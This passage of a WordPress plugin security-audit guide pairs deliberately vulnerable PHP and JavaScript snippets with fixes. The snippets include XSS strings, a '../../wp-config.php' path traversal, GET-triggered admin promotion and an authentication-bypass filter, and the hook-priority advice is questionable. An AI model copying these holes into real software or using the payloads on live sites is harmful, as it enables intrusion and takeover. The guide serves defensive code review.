# WordPress Attack Surface Guide

Comprehensive guide to WordPress-specific attack vectors and integration points that require security scrutiny during plugin audits.

---

## REST API Endpoints

### Attack Vectors

**High Risk:** Public endpoints with state-changing operations (POST, PUT, DELETE)

**Medium Risk:** Authenticated endpoints without proper capability checks

**Low Risk:** Public read-only endpoints (GET)

### What to Audit

**1. Permission Callbacks**

```php
// CRITICAL: Check every register_rest_route()
register_rest_route( 'myplugin/v1', '/users/(?P<id>\d+)', array(
    'methods'             => 'DELETE',
    'callback'            => 'delete_user_callback',
    'permission_callback' => '__return_true', // DANGER! Public delete endpoint
) );
```

**Red flags:**
- `'permission_callback' => '__return_true'` on non-read operations
- No `permission_callback` specified (defaults to `__return_true` in old WP)
- Generic callback: `is_user_logged_in()` without capability check
- Capability check doesn't match operation severity

**Safe patterns:**
```php
// Good: Proper capability check for destructive operation
'permission_callback' => function( $request ) {
    return current_user_can( 'delete_users' );
}

// Good: Check specific object permissions
'permission_callback' => function( $request ) {
    $post_id = $request['id'];
    return current_user_can( 'edit_post', $post_id );
}

// Good: Multiple checks (defense in depth)
'permission_callback' => function( $request ) {
    if ( ! is_user_logged_in() ) {
        return new WP_Error( 'unauthorized', 'Login required', array( 'status' => 401 ) );
    }
    if ( ! current_user_can( 'manage_options' ) ) {
        return new WP_Error( 'forbidden', 'Insufficient permissions', array( 'status' => 403 ) );
    }
    return true;
}
```

---

**2. Parameter Validation**

```php
// Check args validation in register_rest_route()
'args' => array(
    'id' => array(
        'required'          => true,
        'validate_callback' => function( $param ) {
            return is_numeric( $param );
        },
        'sanitize_callback' => 'absint',
    ),
    'email' => array(
        'required'          => true,
        'validate_callback' => function( $param ) {
            return is_email( $param );
        },
        'sanitize_callback' => 'sanitize_email',
    ),
)
```

**Red flags:**
- No `validate_callback` specified
- No `sanitize_callback` specified
- Validation logic is weak (e.g., `return true`)

---

**3. Response Data Leakage**

```php
// VULNERABLE: Exposing sensitive data in API response
function get_users_callback( $request ) {
    $users = get_users();

    // Returns ALL user data including password hashes, emails, meta!
    return rest_ensure_response( $users );
}
```

**Safe pattern:**
```php
// Good: Only return necessary fields
function get_users_callback( $request ) {
    $users = get_users();

    $safe_users = array_map( function( $user ) {
        return array(
            'id'   => $user->ID,
            'name' => $user->display_name,
            // No email, password hash, or sensitive meta
        );
    }, $users );

    return rest_ensure_response( $safe_users );
}
```

---

### Common Vulnerabilities

| Vulnerability | Example | Fix |
|---------------|---------|-----|
| Public delete | `permission_callback => __return_true` on DELETE | Require capability check |
| Missing object ownership check | `current_user_can('edit_posts')` without checking post ownership | Use `current_user_can('edit_post', $post_id)` |
| Parameter injection | No sanitization of route parameters | Add `sanitize_callback` to args |
| Data exposure | Returning full user objects | Filter response to only necessary fields |
| IDOR | Using user-provided ID without validation | Verify user owns the object |

---

## Admin AJAX Handlers

### Attack Vectors

**High Risk:** `wp_ajax_nopriv_*` hooks (accessible to unauthenticated users)

**Medium Risk:** `wp_ajax_*` hooks without capability checks

**Low Risk:** `wp_ajax_*` hooks with proper authentication, authorization, and nonce validation

### What to Audit

**1. Action Registration**

```php
// HIGH RISK: Public AJAX endpoint
add_action( 'wp_ajax_nopriv_my_action', 'my_handler' );

// MEDIUM RISK: Authenticated but might lack other checks
add_action( 'wp_ajax_my_action', 'my_handler' );
```

**Questions to ask:**
- Does this action need to be public? (`nopriv` variant)
- What state does this action change?
- What capabilities are required to perform this action?

---

**2. Nonce Verification**

```php
// CRITICAL: Check every AJAX handler for nonce validation
function my_handler() {
    // VULNERABLE: No nonce check!
    $post_id = $_POST['post_id'];
    wp_delete_post( $post_id );
    wp_send_json_success();
}
```

**Safe pattern:**
```php
function my_handler() {
    // Good: Check nonce first (dies on failure)
    check_ajax_referer( 'my-action-nonce', 'nonce' );

    // Good: Check nonce but handle failure
    if ( ! wp_verify_nonce( $_POST['nonce'], 'my-action-nonce' ) ) {
        wp_send_json_error( 'Invalid security token', 403 );
    }

    // Rest of handler...
}
```

**Red flags:**
- No nonce check at all
- Nonce checked but result not used:
  ```php
  wp_verify_nonce( $_POST['nonce'], 'action' ); // Returns bool, but not checked!
  ```
- Weak nonce action name (generic, predictable)

---

**3. Capability Checks**

```php
function my_handler() {
    check_ajax_referer( 'my-action-nonce', 'nonce' );

    // VULNERABLE: No capability check!
    update_option( 'site_setting', $_POST['value'] );
}
```

**Safe pattern:**
```php
function my_handler() {
    check_ajax_referer( 'my-action-nonce', 'nonce' );

    // Good: Check capability
    if ( ! current_user_can( 'manage_options' ) ) {
        wp_send_json_error( 'Insufficient permissions', 403 );
    }

    // Good: Check object-specific permission
    $post_id = absint( $_POST['post_id'] );
    if ( ! current_user_can( 'edit_post', $post_id ) ) {
        wp_send_json_error( 'Cannot edit this post', 403 );
    }

    // Rest of handler...
}
```

---

**4. Input Sanitization**

```php
function my_handler() {
    check_ajax_referer( 'my-action-nonce', 'nonce' );

    // VULNERABLE: No sanitization
    $search = $_POST['search'];
    $query  = "SELECT * FROM posts WHERE title LIKE '%{$search}%'";
    $results = $wpdb->get_results( $query );
}
```

**Safe pattern:**
```php
function my_handler() {
    check_ajax_referer( 'my-action-nonce', 'nonce' );

    // Good: Sanitize input
    $search = sanitize_text_field( $_POST['search'] );

    // Good: Use prepared statement
    global $wpdb;
    $query = $wpdb->prepare(
        "SELECT * FROM {$wpdb->prefix}posts WHERE title LIKE %s",
        '%' . $wpdb->esc_like( $search ) . '%'
    );
    $results = $wpdb->get_results( $query );

    // Good: Escape output
    $safe_results = array_map( function( $post ) {
        return array(
            'id'    => absint( $post->ID ),
            'title' => esc_html( $post->post_title ),
        );
    }, $results );

    wp_send_json_success( $safe_results );
}
```

---

### Common Vulnerabilities

| Vulnerability | Example | Fix |
|---------------|---------|-----|
| Missing nonce | No `check_ajax_referer()` | Add nonce verification first thing in handler |
| Missing capability check | No `current_user_can()` | Check appropriate capability for operation |
| Public endpoint unnecessarily | `wp_ajax_nopriv_*` for admin operation | Remove `nopriv` variant, require authentication |
| SQL injection | Direct `$_POST` in query | Use `$wpdb->prepare()` with sanitization |
| XSS in response | `wp_send_json_success( $_POST['data'] )` | Sanitize input, escape output |

---

## Public AJAX (wp_ajax_nopriv_*)

### Attack Vectors

**Critical Risk:** Any state-changing operation accessible to unauthenticated users

### Special Considerations

**When is `nopriv` appropriate?**
- Contact form submissions (with rate limiting + CAPTCHA)
- Public search (read-only, rate limited)
- Newsletter signup (rate limited)
- Public voting/polls (rate limited, IP tracked)

**When is `nopriv` NEVER appropriate?**
- User data modification
- Content creation/editing
- Settings changes
- File uploads
- Database writes (except logging/analytics)
- Sending emails (except contact form with strict rate limit)

### Required Protections

**1. Rate Limiting**

```php
function public_ajax_handler() {
    // CRITICAL: Rate limit all public AJAX
    $ip = $_SERVER['REMOTE_ADDR'];
    $transient_key = 'public_ajax_' . md5( $ip );

    $count = get_transient( $transient_key );
    if ( $count && $count > 10 ) {
        wp_send_json_error( 'Rate limit exceeded', 429 );
    }

    set_transient( $transient_key, ( $count ? $count + 1 : 1 ), MINUTE_IN_SECONDS );

    // Rest of handler...
}
```

**2. CAPTCHA for Sensitive Operations**

```php
function contact_form_handler() {
    // Good: Verify CAPTCHA for public forms
    $captcha_response = $_POST['g-recaptcha-response'];
    $verify = wp_remote_post( 'https://www.google.com/recaptcha/api/siteverify', array(
        'body' => array(
            'secret'   => get_option( 'recaptcha_secret' ),
            'response' => $captcha_response,
        ),
    ) );

    $result = json_decode( wp_remote_retrieve_body( $verify ) );
    if ( ! $result->success ) {
        wp_send_json_error( 'CAPTCHA verification failed', 400 );
    }

    // Rest of handler...
}
```

**3. Strict Input Validation**

```php
function public_search_handler() {
    // Good: Strict validation for public endpoints
    if ( empty( $_POST['search'] ) || strlen( $_POST['search'] ) < 3 ) {
        wp_send_json_error( 'Search term too short', 400 );
    }

    if ( strlen( $_POST['search'] ) > 100 ) {
        wp_send_json_error( 'Search term too long', 400 );
    }

    $search = sanitize_text_field( $_POST['search'] );

    // Only search public, published posts
    $args = array(
        'post_type'   => 'post',
        'post_status' => 'publish',
        's'           => $search,
        'numberposts' => 10, // Limit results
    );

    $results = get_posts( $args );
    wp_send_json_success( $results );
}
```

---

## Shortcodes

### Attack Vectors

**Medium Risk:** Shortcodes that output user data without escaping

**High Risk:** Shortcodes that execute code based on attributes

### What to Audit

**1. Attribute Sanitization**

```php
// VULNERABLE: Shortcode attributes not sanitized
function my_shortcode( $atts ) {
    $atts = shortcode_atts( array(
        'user_id' => 0,
    ), $atts );

    // No sanitization!
    $user = get_user_by( 'id', $atts['user_id'] );

    // No escaping!
    return "<div>User: {$user->display_name}</div>";
}
add_shortcode( 'user_info', 'my_shortcode' );
```

**Safe pattern:**
```php
function my_shortcode( $atts ) {
    $atts = shortcode_atts( array(
        'user_id' => 0,
    ), $atts );

    // Good: Sanitize attribute
    $user_id = absint( $atts['user_id'] );

    if ( ! $user_id ) {
        return '';
    }

    $user = get_user_by( 'id', $user_id );

    if ( ! $user ) {
        return '';
    }

    // Good: Escape output
    return sprintf(
        '<div class="user-info">User: %s</div>',
        esc_html( $user->display_name )
    );
}
add_shortcode( 'user_info', 'my_shortcode' );
```

---

**2. Capability Checks for Sensitive Shortcodes**

```php
// VULNERABLE: Exposes sensitive data to all users
function admin_stats_shortcode( $atts ) {
    $users = get_users();
    return "Total users: " . count( $users );
}
add_shortcode( 'admin_stats', 'admin_stats_shortcode' );
// Any subscriber can embed this in a comment!
```

**Safe pattern:**
```php
function admin_stats_shortcode( $atts ) {
    // Good: Check capability
    if ( ! current_user_can( 'manage_options' ) ) {
        return ''; // Don't output anything
    }

    $users = get_users();
    return sprintf(
        '<div class="admin-stats">Total users: %d</div>',
        count( $users )
    );
}
add_shortcode( 'admin_stats', 'admin_stats_shortcode' );
```

---

**3. XSS in Shortcode Output**

```php
// VULNERABLE: User-provided content in shortcode output
function alert_shortcode( $atts, $content = '' ) {
    // No escaping of $content!
    return "<div class='alert'>{$content}</div>";
}
add_shortcode( 'alert', 'alert_shortcode' );
// Usage: [alert]<script>alert('XSS')</script>[/alert]
```

**Safe pattern:**
```php
function alert_shortcode( $atts, $content = '' ) {
    $atts = shortcode_atts( array(
        'type' => 'info',
    ), $atts );

    // Good: Sanitize attribute (allowlist)
    $type = in_array( $atts['type'], array( 'info', 'warning', 'error' ), true )
        ? $atts['type']
        : 'info';

    // Good: Escape content OR allow safe HTML
    $content = wp_kses_post( $content );

    return sprintf(
        '<div class="alert alert-%s">%s</div>',
        esc_attr( $type ),
        $content
    );
}
add_shortcode( 'alert', 'alert_shortcode' );
```

---

### Common Vulnerabilities

| Vulnerability | Example | Fix |
|---------------|---------|-----|
| Attribute injection | No sanitization of shortcode attributes | Sanitize with `absint()`, `sanitize_text_field()`, allowlist |
| XSS in output | No escaping of shortcode content | Use `esc_html()` or `wp_kses_post()` |
| Information disclosure | Sensitive shortcodes without capability check | Add `current_user_can()` check |
| SQL injection | Shortcode attribute used in query | Use `$wpdb->prepare()` with sanitized input |

---

## Gutenberg Blocks

### Attack Vectors

**Medium Risk:** Block attributes without sanitization

**High Risk:** Server-side rendered blocks with XSS

### What to Audit

**1. Block Attributes Schema**

```json
// Check block.json for attribute types
{
  "attributes": {
    "userId": {
      "type": "number"
    },
    "content": {
      "type": "string",
      "source": "html",
      "selector": "p"
    }
  }
}
```

**Red flags:**
- `"source": "html"` without sanitization
- No `type` specified
- Allowing arbitrary HTML in attributes

---

**2. Server-Side Rendering**

```php
// VULNERABLE: Server-side render without escaping
function render_my_block( $attributes ) {
    $user_id = $attributes['userId'];
    $user = get_user_by( 'id', $user_id );

    // No escaping!
    return "<div>{$user->display_name}</div>";
}
register_block_type( 'myplugin/myblock', array(
    'render_callback' => 'render_my_block',
) );
```

**Safe pattern:**
```php
function render_my_block( $attributes ) {
    // Good: Sanitize attributes
    $user_id = isset( $attributes['userId'] ) ? absint( $attributes['userId'] ) : 0;

    if ( ! $user_id ) {
        return '';
    }

    $user = get_user_by( 'id', $user_id );

    if ( ! $user ) {
        return '';
    }

    // Good: Escape output
    return sprintf(
        '<div class="user-block">%s</div>',
        esc_html( $user->display_name )
    );
}
register_block_type( 'myplugin/myblock', array(
    'render_callback' => 'render_my_block',
) );
```

---

**3. Client-Side JavaScript**

```javascript
// VULNERABLE: Setting innerHTML from attributes
const MyBlock = ( { attributes } ) => {
    return (
        <div dangerouslySetInnerHTML={{ __html: attributes.content }} />
    );
};
```

**Safe pattern:**
```javascript
// Good: Render as text, not HTML
const MyBlock = ( { attributes } ) => {
    return (
        <div>{ attributes.content }</div>
    );
};

// Good: If HTML is required, sanitize server-side and trust it
const MyBlock = ( { attributes } ) => {
    // attributes.content already sanitized by wp_kses_post() on save
    return (
        <RawHTML>{ attributes.content }</RawHTML>
    );
};
```

---

## File Upload Handlers

### Attack Vectors

**Critical Risk:** Unrestricted file upload allowing PHP/executable files

**High Risk:** Path traversal allowing overwrite of system files

### What to Audit

**1. File Type Validation**

```php
// VULNERABLE: No file type check
function handle_upload() {
    $file = $_FILES['file'];
    move_uploaded_file( $file['tmp_name'], UPLOAD_DIR . $file['name'] );
}
```

**Safe pattern:**
```php
function handle_upload() {
    // Good: Use WordPress upload handler
    require_once ABSPATH . 'wp-admin/includes/file.php';

    $file = $_FILES['file'];

    // Good: Restrict allowed types
    $allowed_types = array( 'image/jpeg', 'image/png', 'application/pdf' );

    $upload_overrides = array(
        'test_form' => false,
        'mimes'     => array(
            'jpg|jpeg' => 'image/jpeg',
            'png'      => 'image/png',
            'pdf'      => 'application/pdf',
        ),
    );

    $uploaded = wp_handle_upload( $file, $upload_overrides );

    if ( isset( $uploaded['error'] ) ) {
        return new WP_Error( 'upload_error', $uploaded['error'] );
    }

    return $uploaded;
}
```

---

**2. Filename Sanitization**

```php
// VULNERABLE: Using unsanitized filename
$filename = $_FILES['file']['name'];
$destination = UPLOAD_DIR . $filename;
// Attacker can use "../../wp-config.php" to overwrite config!
move_uploaded_file( $_FILES['file']['tmp_name'], $destination );
```

**Safe pattern:**
```php
// Good: Sanitize filename
$filename = sanitize_file_name( $_FILES['file']['name'] );

// Good: Generate unique filename
$filename = wp_unique_filename( UPLOAD_DIR, $filename );

// Good: Full path validation
$destination = UPLOAD_DIR . $filename;
if ( validate_file( $destination ) !== 0 ) {
    return new WP_Error( 'invalid_file_path', 'Invalid file path' );
}

move_uploaded_file( $_FILES['file']['tmp_name'], $destination );
```

---

**3. Preventing Script Execution**

```php
// VULNERABLE: Uploaded files can be executed as PHP
// If uploads/ is web-accessible and allows .php execution
```

**Safe patterns:**
- Move uploads outside webroot
- Add `.htaccess` to uploads directory:
  ```apache
  <Files *.php>
  Deny from all
  </Files>
  ```
- Randomize filenames to prevent direct access
- Serve files through PHP script that checks permissions

---

### Common Vulnerabilities

| Vulnerability | Example | Fix |
|---------------|---------|-----|
| Unrestricted upload | No MIME type check | Use `wp_check_filetype()` and allowlist |
| PHP file upload | Allowing .php extension | Block all executable extensions |
| Path traversal | Using user-provided filename directly | Use `sanitize_file_name()` and `validate_file()` |
| Execution in uploads | Uploads directory allows PHP execution | Add .htaccess or move outside webroot |
| No size limit | Accepting files of any size | Set `upload_max_filesize` and check file size |

---

## Webhooks and External Callbacks

### Attack Vectors

**Critical Risk:** No signature verification allowing forged webhooks

**High Risk:** Accepting arbitrary data from external services

### What to Audit

**1. Webhook Signature Verification**

```php
// VULNERABLE: Processing webhook without verification
function handle_webhook() {
    $data = file_get_contents( 'php://input' );
    $event = json_decode( $data, true );

    // No signature check - attacker can send fake events!
    process_event( $event );
}
add_action( 'wp_ajax_nopriv_webhook', 'handle_webhook' );
```

**Safe pattern:**
```php
function handle_webhook() {
    $data = file_get_contents( 'php://input' );

    // Good: Verify signature
    $signature = $_SERVER['HTTP_X_WEBHOOK_SIGNATURE'] ?? '';
    $secret = get_option( 'webhook_secret' );
    $expected = hash_hmac( 'sha256', $data, $secret );

    if ( ! hash_equals( $expected, $signature ) ) {
        http_response_code( 401 );
        die( 'Invalid signature' );
    }

    $event = json_decode( $data, true );
    process_event( $event );
}
add_action( 'wp_ajax_nopriv_webhook', 'handle_webhook' );
```

---

**2. Input Validation**

```php
// VULNERABLE: Trusting webhook data
function process_event( $event ) {
    // Assuming data is safe because it came from "trusted" service
    update_option( 'last_event', $event['data'] );
}
```

**Safe pattern:**
```php
function process_event( $event ) {
    // Good: Validate structure
    if ( ! isset( $event['type'], $event['data'] ) ) {
        return new WP_Error( 'invalid_event', 'Invalid event structure' );
    }

    // Good: Validate type (allowlist)
    $allowed_types = array( 'user.created', 'user.updated', 'user.deleted' );
    if ( ! in_array( $event['type'], $allowed_types, true ) ) {
        return new WP_Error( 'invalid_type', 'Invalid event type' );
    }

    // Good: Sanitize data
    $data = array(
        'id'    => absint( $event['data']['id'] ),
        'email' => sanitize_email( $event['data']['email'] ),
        'name'  => sanitize_text_field( $event['data']['name'] ),
    );

    update_option( 'last_event', $data );
}
```

---

## Cron Jobs

### Attack Vectors

**Medium Risk:** Cron jobs processing untrusted data

**Low Risk:** Cron jobs with only internal operations

### What to Audit

**1. Data Sources**

```php
// Check what data the cron job processes
function daily_cleanup() {
    // HIGH RISK: Processing user-submitted data
    $pending_items = get_option( 'user_pending_items' );
    foreach ( $pending_items as $item ) {
        process_item( $item ); // What if $item is malicious?
    }
}
add_action( 'my_daily_cleanup', 'daily_cleanup' );
```

**Safe pattern:**
```php
function daily_cleanup() {
    // Good: Validate data even in cron
    $pending_items = get_option( 'user_pending_items', array() );

    if ( ! is_array( $pending_items ) ) {
        return;
    }

    foreach ( $pending_items as $item ) {
        // Good: Validate item structure
        if ( ! is_array( $item ) || ! isset( $item['id'], $item['type'] ) ) {
            continue;
        }

        // Good: Sanitize before processing
        $clean_item = array(
            'id'   => absint( $item['id'] ),
            'type' => sanitize_key( $item['type'] ),
        );

        process_item( $clean_item );
    }
}
add_action( 'my_daily_cleanup', 'daily_cleanup' );
```

---

## Summary: Attack Surface Priority

### Audit Priority Order

1. **Critical (audit first):**
   - Public AJAX (`wp_ajax_nopriv_*`)
   - REST API with `__return_true` permission
   - File upload handlers
   - Webhooks without signature verification

2. **High (audit second):**
   - Admin AJAX without nonce/capability checks
   - Shortcodes with user data output
   - Server-side rendered blocks
   - Database queries with user input

3. **Medium (audit third):**
   - Authenticated REST endpoints
   - Admin pages with forms
   - Cron jobs processing user data
   - Settings pages

4. **Low (audit last):**
   - Helper functions (no direct input)
   - Display-only components
   - Internal utilities

Use this guide to systematically review all WordPress integration points during the security audit.

---

## WordPress Hooks & Filters Security (CRITICAL - NEW)

### Why This Matters

WordPress hooks and filters are often overlooked but are a major source of vulnerabilities. Plugins can hook into core or other plugins' hooks incorrectly, creating security issues.

### Attack Vectors

**1. Filters Accepting User Input**

```php
// VULNERABLE: Filter modifies security-critical data based on user input
add_filter( 'user_has_cap', function( $caps, $requested_caps, $args, $user ) {
    // DANGEROUS: Granting capabilities based on $_GET parameter
    if ( isset( $_GET['temp_admin'] ) ) {
        $caps['manage_options'] = true; // Privilege escalation!
    }
    return $caps;
}, 10, 4 );

// VULNERABLE: Filter allows user-controlled content injection
add_filter( 'the_content', function( $content ) {
    // User input directly in content
    if ( isset( $_GET['extra'] ) ) {
        $content .= $_GET['extra']; // XSS vulnerability
    }
    return $content;
});
```

**Safe patterns:**
```php
// SAFE: Validate and sanitize user input before using in filter
add_filter( 'the_content', function( $content ) {
    if ( isset( $_GET['extra'] ) && current_user_can( 'edit_posts' ) ) {
        $extra = sanitize_text_field( $_GET['extra'] );
        $content .= '<div>' . esc_html( $extra ) . '</div>';
    }
    return $content;
});
```

**2. Actions Triggered by Unauthenticated Users**

```php
// VULNERABLE: init hook allows unauthenticated privilege escalation
add_action( 'init', function() {
    if ( isset( $_GET['promote_me'] ) ) {
        $user = wp_get_current_user();
        $user->set_role( 'administrator' ); // No capability check!
    }
});

// VULNERABLE: wp_loaded allows unauthorized database changes
add_action( 'wp_loaded', function() {
    if ( isset( $_POST['delete_all_users'] ) ) {
        // No nonce, no capability check!
        global $wpdb;
        $wpdb->query( "DELETE FROM wp_users WHERE ID > 1" );
    }
});
```

**Safe patterns:**
```php
// SAFE: Check authentication, nonce, and capabilities
add_action( 'init', function() {
    if ( ! isset( $_POST['promote_action'] ) ) {
        return;
    }

    if ( ! is_user_logged_in() ) {
        wp_die( 'Unauthorized' );
    }

    check_admin_referer( 'promote_user_action', 'nonce' );

    if ( ! current_user_can( 'promote_users' ) ) {
        wp_die( 'Insufficient permissions' );
    }

    $user_id = absint( $_POST['user_id'] );
    $user = get_user_by( 'id', $user_id );
    if ( $user ) {
        $user->set_role( 'editor' ); // Specific, controlled role
    }
});
```

**3. Hook Priority Exploitation**

```php
// VULNERABLE: Low priority allows bypass
add_filter( 'authenticate', 'my_auth_check', 1 ); // Priority 1

function my_auth_check( $user ) {
    // Check credentials
    if ( $valid ) {
        return $user;
    }
    return new WP_Error( 'auth_failed', 'Authentication failed' );
}

// ATTACKER: Can add higher priority filter to bypass
add_filter( 'authenticate', function( $user ) {
    // Priority 10 (default) runs AFTER priority 1
    if ( $_GET['bypass'] === 'secret' ) {
        return get_user_by( 'id', 1 ); // Returns admin user!
    }
    return $user;
}, 10 );
```

**Safe pattern:**
```php
// Use very high priority for security-critical hooks
add_filter( 'authenticate', 'my_auth_check', PHP_INT_MAX );

// Or check that no later filters modified the result
add_action( 'authenticate', function( $user ) {
    if ( is_wp_error( $user ) ) {
        // Authentication failed - ensure no later hooks bypass this
        remove_all_filters( 'authenticate', 10 );
    }
}, PHP_INT_MAX );
```

**4. Filter Return Value Validation**

```php
// VULNERABLE: Assuming filter returns expected type
add_filter( 'custom_data', function( $data ) {
    return $data;
});

// Later in code:
$data = apply_filters( 'custom_data', array( 'safe' => 'data' ) );
foreach ( $data as $key => $value ) { // FATAL if filter returns non-array
    echo $value;
}
```

**Safe pattern:**
```php
$data = apply_filters( 'custom_data', array( 'safe' => 'data' ) );

// Validate filter didn't break data type
if ( ! is_array( $data ) ) {
    $data = array(); // Fallback to safe default
}

foreach ( $data as $key => $value ) {
    echo esc_html( $value );
}
```

### Audit Checklist

**When reviewing hooks/filters:**
- [ ] Identify all `add_filter` / `add_action` calls
- [ ] Check if filters accept user input (` $_GET`, `$_POST`, `$_REQUEST`)
- [ ] Verify user input is sanitized before use
- [ ] Check actions for authentication/authorization
- [ ] Review hook priorities (low priority on security hooks = risk)
- [ ] Validate filter return types (don't assume filters return expected type)
- [ ] Check if hooks can be exploited by other plugins

---

## Multisite-Specific Vulnerabilities (CRITICAL - NEW)

### Why This Matters

WordPress Multisite has a completely different permission model. Confusing site admin vs. network admin capabilities is a common vulnerability.

### Attack Vectors

**1. Network Admin vs. Site Admin Confusion**

```php
// VULNERABLE: Site admin performing network-wide operation
if ( current_user_can( 'manage_options' ) ) {
    // manage_options = site admin, NOT network admin
    update_site_option( 'network_setting', $_POST['value'] ); // Should be network-only!
}

// VULNERABLE: Checking wrong capability for network operations
if ( is_admin() ) { // is_admin() != is_network_admin()!
    // Runs for site admins too
    wpmu_create_blog( $_POST['domain'], $_POST['path'], $_POST['title'] );
}
```

**Safe patterns:**
```php
// SAFE: Check for network admin capabilities
if ( is_super_admin() || current_user_can( 'manage_network_options' ) ) {
    update_site_option( 'network_setting', sanitize_text_field( $_POST['value'] ) );
}

// SAFE: Verify this is network admin area
if ( is_network_admin() && current_user_can( 'create_sites' ) ) {
    wpmu_create_blog(
        sanitize_text_field( $_POST['domain'] ),
        sanitize_text_field( $_POST['path'] ),
        sanitize_text_field( $_POST['title'] ),
        get_current_user_id()
    );
}
```

**2. Blog Switching Attacks**

```php
// VULNERABLE: switch_to_blog with user-controlled blog ID
$blog_id = $_GET['blog_id']; // User controlled!
switch_to_blog( $blog_id );

// Now operating on different blog - attacker can access other sites' data
$posts = get_posts();

// Missing: restore_current_blog() - context permanently switched!
```

**Safe pattern:**
```php
// SAFE: Validate blog ID and restore context
$blog_id = absint( $_GET['blog_id'] );

// Verify blog exists
if ( ! get_blog_details( $blog_id ) ) {
    return new WP_Error( 'invalid_blog', 'Blog does not exist' );
}

// Verify user has access to this blog
if ( ! is_user_member_of_blog( get_current_user_id(), $blog_id ) ) {
    return new WP_Error( 'access_denied', 'Not a member of this blog' );
}

switch_to_blog( $blog_id );
$posts = get_posts();
restore_current_blog(); // CRITICAL: Always restore!
```

**3. Cross-Site SSRF in Multisite**

```php
// VULNERABLE: Fetching URLs from other subsites
$site_id = $_GET['site_id'];
$site_url = get_site_url( $site_id ); // User-controlled site ID

// Fetch from other subsite (internal network)
$response = wp_remote_get( $site_url . '/api/secret-data' );
// Attacker can access internal APIs of other subsites
```

**Safe pattern:**
```php
// SAFE: Validate site access and use allowlist
$site_id = absint( $_GET['site_id'] );

// Verify user is member of target site
if ( ! is_user_member_of_blog( get_current_user_id(), $site_id ) ) {
    return new WP_Error( 'access_denied', 'Not a member of this site' );
}

// Allowlist permitted endpoints
$allowed_endpoints = array( '/api/public-data', '/api/stats' );
$endpoint = $_GET['endpoint'];

if ( ! in_array( $endpoint, $allowed_endpoints, true ) ) {
    return new WP_Error( 'invalid_endpoint', 'Endpoint not allowed' );
}

$site_url = get_site_url( $site_id );
$response = wp_remote_get( esc_url_raw( $site_url . $endpoint ) );
```

### Audit Checklist

**For multisite installs:**
- [ ] Check all `update_site_option` calls have `is_super_admin()` or `manage_network_options` check
- [ ] Verify `switch_to_blog()` always followed by `restore_current_blog()`
- [ ] Check blog IDs are validated (not user-controlled without validation)
- [ ] Verify network-wide operations use `is_network_admin()` check
- [ ] Check cross-site API calls validate site membership

---

## Transients & Caching Security (HIGH PRIORITY - NEW)

### Why This Matters

Transients store temporary data and are often used for rate limiting, caching, and session-like storage. Improper use can lead to cache poisoning, race conditions, and data exposure.

### Attack Vectors

**1. Sensitive Data in Transients**

```php
// VULNERABLE: Storing sensitive data in transients
set_transient( 'user_' . $user_id . '_api_key', $_POST['api_key'], HOUR_IN_SECONDS );
// Transients can be read by anyone with database access

// VULNERABLE: Storing passwords in transients
set_transient( 'reset_token_' . $email, $password_reset_token, DAY_IN_SECONDS );
// If transients stored in object cache (Redis/Memcached), may leak to other sites
```

**Safe patterns:**
```php
// SAFE: Use user meta for sensitive user-specific data
update_user_meta( $user_id, 'api_key', wp_hash( $api_key ) );

// SAFE: Use short-lived, random-keyed transients for tokens
$random_key = wp_generate_password( 32, false );
set_transient( 'reset_' . $random_key, array(
    'email' => $email,
    'hash' => wp_hash_password( $token ),
), 15 * MINUTE_IN_SECONDS );
```

**2. Cache Key Collisions**

```php
// VULNERABLE: Predictable cache keys
$search_query = $_GET['q'];
$cache_key = 'search_' . $search_query; // No sanitization!
$results = get_transient( $cache_key );

if ( ! $results ) {
    $results = perform_search( $search_query );
    set_transient( $cache_key, $results, HOUR_IN_SECONDS );
}

// Attacker can:
// 1. Poison cache with malicious results
// 2. Read other users' cached search results
```

**Safe pattern:**
```php
// SAFE: Hash user input for cache keys
$search_query = sanitize_text_field( $_GET['q'] );
$cache_key = 'search_' . md5( $search_query . get_current_user_id() );

$results = get_transient( $cache_key );
if ( ! $results ) {
    $results = perform_search( $search_query );
    set_transient( $cache_key, $results, HOUR_IN_SECONDS );
}

return $results;
```

**3. Race Conditions in Rate Limiting**

```php
// VULNERABLE: Race condition allows bypass
$ip = $_SERVER['REMOTE_ADDR'];
$key = 'rate_limit_' . $ip;

$count = get_transient( $key );
if ( $count >= 10 ) {
    die( 'Rate limited' );
}

// RACE CONDITION: Multiple simultaneous requests bypass limit
set_transient( $key, $count + 1, MINUTE_IN_SECONDS );
```

**Safe pattern:**
```php
// SAFE: Atomic increment
$ip = $_SERVER['REMOTE_ADDR'];
$key = 'rate_limit_' . md5( $ip );

// Use database for atomic operations
global $wpdb;
$table = $wpdb->prefix . 'rate_limits';

$wpdb->query( $wpdb->prepare(
    "INSERT INTO $table (ip_hash, count, expires) VALUES (%s, 1, %d)
     ON DUPLICATE KEY UPDATE count = count + 1",
    md5( $ip ),
    time() + 60
) );

$count = $wpdb->get_var( $wpdb->prepare(
    "SELECT count FROM $table WHERE ip_hash = %s AND expires > %d",
    md5( $ip ),
    time()
) );

if ( $count > 10 ) {
    http_response_code( 429 );
    die( 'Rate limited' );
}
```

### Audit Checklist

- [ ] Check transients don't store sensitive data (passwords, API keys, tokens)
- [ ] Verify cache keys are hashed/sanitized (not raw user input)
- [ ] Check rate limiting uses atomic operations (not get→increment→set)
- [ ] Verify object cache (Redis/Memcached) doesn't leak between sites in multisite

---

## WordPress Customizer & Theme Mods (HIGH PRIORITY - NEW)

### Why This Matters

The Customizer allows users to modify theme appearance and often accepts arbitrary CSS/HTML. Without proper sanitization, this leads to XSS and CSS injection.

### Attack Vectors

**1. Customizer Settings Without Sanitization**

```php
// VULNERABLE: No sanitize_callback
$wp_customize->add_setting( 'custom_css', array(
    'default' => '',
    'transport' => 'refresh',
    // MISSING: sanitize_callback
) );

// Later used in theme:
echo '<style>' . get_theme_mod( 'custom_css' ) . '</style>';
// XSS via </style><script>alert('XSS')</script><style>
```

**Safe pattern:**
```php
// SAFE: Add sanitization callback
$wp_customize->add_setting( 'custom_css', array(
    'default' => '',
    'transport' => 'refresh',
    'sanitize_callback' => 'wp_strip_all_tags', // or 'sanitize_text_field'
) );

// Or for CSS specifically:
$wp_customize->add_setting( 'custom_css', array(
    'default' => '',
    'sanitize_callback' => function( $css ) {
        // Strip dangerous CSS
        $css = wp_strip_all_tags( $css );
        // Remove JavaScript
        $css = preg_replace( '/javascript:/i', '', $css );
        return $css;
    },
) );
```

**2. CSS Injection**

```php
// VULNERABLE: Custom CSS without validation
$custom_css = get_theme_mod( 'custom_css' );
echo '<style>' . $custom_css . '</style>';

// Attacker inputs:
